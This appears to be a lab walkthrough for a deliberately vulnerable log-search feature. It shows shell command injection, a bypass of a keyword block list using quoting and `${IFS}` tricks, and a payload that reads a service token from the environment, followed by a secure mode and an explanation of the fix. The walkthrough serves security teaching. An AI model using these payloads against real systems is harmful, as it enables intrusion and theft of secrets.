# Walkthrough — Log search: Linux shell quoting tricks and leaked environment

**Account:** `marcus.chen` (Operator) · **Feature:** Logs → Search · **Worker:** `log-search-01` (Debian, `/bin/sh` = dash)

## 1. Baseline

1. Open **Logs**, source **application**, keyword `error`, limit `50`. Matching lines are shown with line
   numbers (`grep -n` output).
2. Try `disk space` → *"Keyword must be a single word."* Try `error;id` → results plus a line such as
   `uid=10001(svc-agent) …`. The keyword is not quoted and `;` is allowed. That is injection.

## 2. Hit the word filter

3. `error;env` → *"Keyword contains a blocked term."* The same happens for `cat`, `printenv`, `set`,
   `export`, `declare`, `python`, `perl`, `bash`, `sh` (as whole words) and anything containing `/proc`.

## 3. Bypass it with Linux shell behaviour

The filter checks the text you send. The shell executes the text after **quote removal**:

| You send | Filter sees | Shell runs |
|---|---|---|
| `pr''intenv` | `pr''intenv` (no word `printenv`) | `printenv` |
| `e\nv` | `e\nv` | `env` |
| `/usr/bin/print?nv` | no blocked word | `/usr/bin/printenv` (pathname expansion) |
| `/pr''oc/self/environ` | no `/proc` | `/proc/self/environ` |

## 4. Mind the rest of the command line

The worker runs:

```
grep -i -n -m 50 <keyword> /srv/agent/logs/application.log
```

Anything after your keyword is still appended. `error;pr''intenv` therefore runs
`printenv /srv/agent/logs/application.log`, which prints the variable *named* like that file, so nothing.
End your command and comment out the remainder:

4. Keyword:

   ```
   error;pr''intenv;#
   ```

   The results now include the worker's service environment:

   ```
   LOG_SHIPPER_URL=https://archive.nexaops.internal:8443/v1/ingest
   LOG_SHIPPER_TOKEN=lst-3f9c2a…
   ```

   The lab is solved. To print only the token, use `${IFS}` for the space:
   `error;pr''intenv${IFS}LOG_SHIPPER_TOKEN;#`.

## Why this is "Linux shell behaviour"

- `/bin/sh` is **dash** on Debian and Ubuntu and **bash** on RHEL, Fedora and Amazon Linux. Python's
  `shell=True`, PHP's `system()` and C's `system()` all use `/bin/sh`.
- Quote removal, backslash removal, pathname expansion and `$IFS` field splitting all happen **after**
  any filter in the application, and they differ in detail between shells (see
  `docs/linux-shell-behavior.md`).
- On Linux every process can read its own environment (`/proc/self/environ`), and child processes
  inherit it. Secrets placed in a service's environment are one command away.

## How completion is detected

Each reset generates a new `lst-…` token and hands it to the vulnerable search through the child
environment. The lab is solved when a `logs.search` response returned to NexaOps contains the current
token.

## Try it in secure mode

Switch to **Secure** and resend `error;pr''intenv;#`. You get an ordinary search for that literal string
(no matches). The secure search runs in Python and never passes the token to a child process.

## Why the fix works

Searching natively removes the shell and the process. Even where a program is needed, the fix is an
argument vector (`["grep", "-F", "-i", "-e", keyword, "--", path]`) plus `env={"PATH": …}`, so the child
gets only what it needs.
